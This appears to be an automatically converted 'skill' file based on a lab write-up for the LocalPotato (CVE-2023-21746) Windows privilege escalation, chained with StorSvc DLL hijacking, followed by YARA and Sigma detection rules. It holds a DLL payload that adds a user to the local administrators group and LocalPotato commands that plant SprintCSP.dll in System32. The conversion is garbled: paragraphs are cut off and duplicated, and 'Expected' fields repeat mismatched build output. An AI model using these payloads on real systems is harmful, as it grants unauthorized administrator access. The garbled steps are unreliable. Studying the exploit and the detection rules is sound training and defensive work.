---
id: challenge-localpotato-ef321b
name: LocalPotato
description: Learn how to elevate your privileges on Windows using LocalPotato (CVE-2023-21746).
category: misc
triggers: [localpotato, encoding, unknown]
tools: [strings, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-tryhackme-and-hackthebox-65658ad23066
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# LocalPotato

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-tryhackme-and-hackthebox-65658ad23066.json` (`TECH-2C227FF4A7031A05`)
**Source validation:** `imported`

## When to use

- LocalPotato
- encoding
- Unknown

## Steps

### 1. Abusing StorSvc to Execute Commands

So far, we have used LocalPotato to write arbitrary files to the target machine. To get a privileged shell, we still need to figure out how to use the arbitrary write to run a command. Recently, another privilege escalation vector was found, where an attacker could hijack a missing DLL to run arbitrary commands with SYSTEM privileges. The only problem with this vector was that an attacker would need to write a DLL into the system's PATH to trigger it. By default, Windows PATH will only include d

```bash
#if defined(_M_AMD64)

//#define WIN10
//#define WIN11
#define WIN2019
//#define WIN2022

...
```

**Expected:** system search //#define WIN10 //#define WIN11 #define WIN2019 //#define WIN2022 search developer command ********************************************************************** ** Visual Studio 2022 Developer Command Prompt v17.4.5 ** Copyright (c) 2022 Microsoft Corporation ********************************************************************** C:\Program Files\Microsoft Visual Studio\2022\Community>cd C:\tools\LPE via StorSvc\RpcClient\ C:\tools\LPE via StorSvc\RpcClient>msbuild RpcClient.sln MS

### 2. Abusing StorSvc to Execute Commands (command 2)

So far, we have used LocalPotato to write arbitrary files to the target machine. To get a privileged shell, we still need to figure out how to use the arbitrary write to run a command. Recently, another privilege escalation vector was found, where an attacker could hijack a missing DLL to run arbitrary commands with SYSTEM privileges. The only problem with this vector was that an attacker would need to write a DLL into the system's PATH to trigger it. By default, Windows PATH will only include d Documented artifact: C:\> cd C:\tools\LPE via StorSvc\RpcClient\ C:\tools\LPE via StorSvc\RpcClient> msbuild RpcClient.sln ... some output ommitted ... Build succeeded. 0 Warning(s) 0 Error(s) C:\tools\LPE via StorSvc\RpcClient> move x64\Debug\RpcClient.exe C:\Users\user\Desktop\

**Expected:** system search //#define WIN10 //#define WIN11 #define WIN2019 //#define WIN2022 search developer command ********************************************************************** ** Visual Studio 2022 Developer Command Prompt v17.4.5 ** Copyright (c) 2022 Microsoft Corporation ********************************************************************** C:\Program Files\Microsoft Visual Studio\2022\Community>cd C:\tools\LPE via StorSvc\RpcClient\ C:\tools\LPE via StorSvc\RpcClient>msbuild RpcClient.sln MS

### 3. Abusing StorSvc to Execute Commands (command 3)

So far, we have used LocalPotato to write arbitrary files to the target machine. To get a privileged shell, we still need to figure out how to use the arbitrary write to run a command. Recently, another privilege escalation vector was found, where an attacker could hijack a missing DLL to run arbitrary commands with SYSTEM privileges. The only problem with this vector was that an attacker would need to write a DLL into the system's PATH to trigger it. By default, Windows PATH will only include d

```bash
void DoStuff() {

    // Replace all this code by your payload
    STARTUPINFO si = { sizeof(STARTUPINFO) };
    PROCESS_INFORMATION pi;
    CreateProcess(L"c:\\windows\\system32\\cmd.exe",L" /C net localgroup administrators user /add",
        NULL, NULL, FALSE, NORMAL_PRIORITY_CLASS, NULL, L"C:\\Windows", &si, &pi);

    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);

    return;
}
```

**Expected:** system search //#define WIN10 //#define WIN11 #define WIN2019 //#define WIN2022 search developer command ********************************************************************** ** Visual Studio 2022 Developer Command Prompt v17.4.5 ** Copyright (c) 2022 Microsoft Corporation ********************************************************************** C:\Program Files\Microsoft Visual Studio\2022\Community>cd C:\tools\LPE via StorSvc\RpcClient\ C:\tools\LPE via StorSvc\RpcClient>msbuild RpcClient.sln MS

### 4. Elevating our Privileges

We are now ready to launch the exploit. Make sure you have the LocalPotato.exe exploit, the RpcClient.exe and the SprintCSP.dll files on your desktop before proceeding. If you don't, go back to the previous task to build them. Let's start by verifying that our current user is not a part of the Administrators group: Command Prompt To successfully exploit StorSvc, we need to copy SprintCSP.dll to any directory in the current PATH. We can verify the PATH by running the following command: Command Pr Documented artifact: C:\> net user user User name user Full Name ... some output omitted ... Local Group Memberships *Remote Desktop Users *Users Global Group memberships *None The command completed successfully.

**Expected:** C:\Users\user\Desktop> LocalPotato.exe -i SprintCSP.dll -o \Windows\System32\SprintCSP.dll LocalPotato (aka CVE-2023-21746) by splinter_code & decoder_it [*] Objref Moniker Display Name = objref:TUVPVwEAAAAAAAAAAAAAAMAAAAAAAABGAQAAAAAAAABTIvXDdMIUbap+AepkeJ/yAcgAAMwIwArWEKZ3vRDmhjkAIwAHAEMASABBAE4ARwBFAC0ATQBZAC0ASABPAFMAVABOAEEATQBFAAAABwAxADAALgAxADAALgA0ADAALgAyADMAMQAAAAAACQD//wAAHgD//wAAEAD//wAACgD//wAAFgD//wAAHwD//wAADgD//wAAAAA=: [*] Calling CoGetInstanceFromIStorage with CLSID:{854A20FB-

### 5. Elevating our Privileges (command 2)

We are now ready to launch the exploit. Make sure you have the LocalPotato.exe exploit, the RpcClient.exe and the SprintCSP.dll files on your desktop before proceeding. If you don't, go back to the previous task to build them. Let's start by verifying that our current user is not a part of the Administrators group: Command Prompt To successfully exploit StorSvc, we need to copy SprintCSP.dll to any directory in the current PATH. We can verify the PATH by running the following command: Command Pr Documented artifact: C:\> reg query "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Environment" -v Path Path REG_EXPAND_SZ %SystemRoot%\system32;%SystemRoot%;%SystemRoot%\System32\Wbem; %SYSTEMROOT%\System32\WindowsPowerShell\v1.0\;%SYSTEMROOT%\System32\OpenSSH\; C:\Program Files\Amazon\cfn-bootstrap\

**Expected:** C:\Users\user\Desktop> LocalPotato.exe -i SprintCSP.dll -o \Windows\System32\SprintCSP.dll LocalPotato (aka CVE-2023-21746) by splinter_code & decoder_it [*] Objref Moniker Display Name = objref:TUVPVwEAAAAAAAAAAAAAAMAAAAAAAABGAQAAAAAAAABTIvXDdMIUbap+AepkeJ/yAcgAAMwIwArWEKZ3vRDmhjkAIwAHAEMASABBAE4ARwBFAC0ATQBZAC0ASABPAFMAVABOAEEATQBFAAAABwAxADAALgAxADAALgA0ADAALgAyADMAMQAAAAAACQD//wAAHgD//wAAEAD//wAACgD//wAAFgD//wAAHwD//wAADgD//wAAAAA=: [*] Calling CoGetInstanceFromIStorage with CLSID:{854A20FB-

### 6. Elevating our Privileges (command 3)

We are now ready to launch the exploit. Make sure you have the LocalPotato.exe exploit, the RpcClient.exe and the SprintCSP.dll files on your desktop before proceeding. If you don't, go back to the previous task to build them. Let's start by verifying that our current user is not a part of the Administrators group: Command Prompt To successfully exploit StorSvc, we need to copy SprintCSP.dll to any directory in the current PATH. We can verify the PATH by running the following command: Command Pr Documented artifact: C:\Users\user\Desktop> copy SprintCSP.dll C:\Windows\System32\SprintCSP.dll Access is denied. 0 file(s) copied.

**Expected:** C:\Users\user\Desktop> LocalPotato.exe -i SprintCSP.dll -o \Windows\System32\SprintCSP.dll LocalPotato (aka CVE-2023-21746) by splinter_code & decoder_it [*] Objref Moniker Display Name = objref:TUVPVwEAAAAAAAAAAAAAAMAAAAAAAABGAQAAAAAAAABTIvXDdMIUbap+AepkeJ/yAcgAAMwIwArWEKZ3vRDmhjkAIwAHAEMASABBAE4ARwBFAC0ATQBZAC0ASABPAFMAVABOAEEATQBFAAAABwAxADAALgAxADAALgA0ADAALgAyADMAMQAAAAAACQD//wAAHgD//wAAEAD//wAACgD//wAAFgD//wAAHwD//wAADgD//wAAAAA=: [*] Calling CoGetInstanceFromIStorage with CLSID:{854A20FB-

### 7. Detection/Mitigation

Now that we have understood how thelocalpotatoexploit works and how it can be chained with StorSrv service to execute code as SYSTEM, it's time to see how this can be detected within the system and how to prevent such attacks. As this attack involves an executable running in the command line terminal with arguments, two common ways to detect this activity would be by using the pattern matching tool YARA to detect the file patterns and examining the events generated by the execution of this hack

```bash
rule detect_localpotato {
    meta:
        description = "Detects the localpotato exploit"
    strings:
                $CLSID = "854A20FB-2D44-457D-992F-EF13785D2B51"
		$localpotato = {6c 6f 63 61 6c 70 6f 74 61 74 6f}
		$ntlm = {4e 54 4c 4d}
		$function = "NtQueryInformationProcess"

    condition:
        all of them
}
```

### 8. Detection/Mitigation (command 2)

Now that we have understood how thelocalpotatoexploit works and how it can be chained with StorSrv service to execute code as SYSTEM, it's time to see how this can be detected within the system and how to prevent such attacks. As this attack involves an executable running in the command line terminal with arguments, two common ways to detect this activity would be by using the pattern matching tool YARA to detect the file patterns and examining the events generated by the execution of this hack

```bash
title: HackTool - LocalPotato Execution
id: 6bd75993-9888-4f91-9404-e1e4e4e34b77
status: experimental
description: Detects the execution of the LocalPotato POC based on basic PE metadata information and default CLI examples
references:
    - https://www.localpotato.com/localpotato_html/LocalPotato.html
    - https://github.com/decoder-it/LocalPotato
author: Nasreddine Bencherchali (Nextron Systems)
date: 2023/02/14
tags:
    - attack.defense_evasion
    - attack.privilege_escalation
    - cve.2023.21746
logsource:
    category: process_creation
    product: windows
detection:
    selection_img:
        Image|endswith: '\LocalPotato.exe'
    selection_cli:
        CommandLine|contains|all:
            - '.exe -i C:\'
            - '-o Windows\'
    selection_hash_plain:
        Hashes|contains:
            - 'IMPHASH=E1742EE971D6549E8D4D81115F88F1FC'
            - 'IMPHASH=DD82066EFBA94D7556EF582F247C8BB5'
    selection_hash_ext:
        Imphash:
            - 'E1742EE971D6549E8D4D81115F88F1FC'
            - 'DD82066EFBA94D7556EF582F247C8BB5'
    condition: 1 of selection_*
falsepositives:
    - Unlikely
level: high
```

### 9. Detection/Mitigation (command 3)

Now that we have understood how thelocalpotatoexploit works and how it can be chained with StorSrv service to execute code as SYSTEM, it's time to see how this can be detected within the system and how to prevent such attacks. As this attack involves an executable running in the command line terminal with arguments, two common ways to detect this activity would be by using the pattern matching tool YARA to detect the file patterns and examining the events generated by the execution of this hack

```bash
title: Creation Of Non-Existent System DLL
id: df6ecb8b-7822-4f4b-b412-08f524b4576c
related:
    - id: 6b98b92b-4f00-4f62-b4fe-4d1920215771 # ImageLoad rule
      type: similar
status: experimental
description: Detects the creation of system dlls that are not present on the system. Usually to achieve dll hijacking
references:
    - https://decoded.avast.io/martinchlumecky/png-steganography/
    - https://posts.specterops.io/lateral-movement-scm-and-dll-hijacking-primer-d2f61e8ab992
    - https://clement.notin.org/blog/2020/09/12/CVE-2020-7315-McAfee-Agent-DLL-injection/
    - https://github.com/Wh04m1001/SysmonEoP
    - https://www.hexacorn.com/blog/2013/12/08/beyond-good-ol-run-key-part-5/
    - https://github.com/blackarrowsec/redteam-research/tree/26e6fc0c0d30d364758fa11c2922064a9a7fd309/LPE%20via%20StorSvc
author: Nasreddine Bencherchali (Nextron Systems), fornotes
date: 2022/12/01
modified: 2023/02/15
tags:
    - attack.defense_evasion
    - attack.persistence
    - attack.privilege_escalation
    - attack.t1574.001
    - attack.t1574.002
logsource:
    product: windows
    category: file_event
detection:
    selection:
        - TargetFilename:
            - 'C:\Windows\System32\WLBSCTRL.dll'
            - 'C:\Windows\System32\TSMSISrv.dll'
            - 'C:\Windows\System32\TSVIPSrv.dll'
            - 'C:\Windows\System32\wow64log.dll'
            - 'C:\Windows\System32\WptsExtensions.dll'
            - 'C:\Windows\System32\wbem\wbemcomn.dll'
        - TargetFilename|endswith: '\SprintCSP.dll'
    filter:
        Image|startswith: 'C:\Windows\System32\'
    condition: selection and not filter
falsepositives:
    - Unknown
level: medium
```

## Placeholders to review

`WIN10`, `WIN11`, `WIN2019`, `WIN2022`, `STARTUPINFO`, `PROCESS_INFORMATION`, `NULL`, `FALSE`, `NORMAL_PRIORITY_CLASS`, `CLSID`, `EF13785D2B51`, `POC`, `CLI`, `IMPHASH`, `E1742EE971D6549E8D4D81115F88F1FC`, `DD82066EFBA94D7556EF582F247C8BB5`, `DLL`, `CVE`, `LPE`, `WLBSCTRL`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
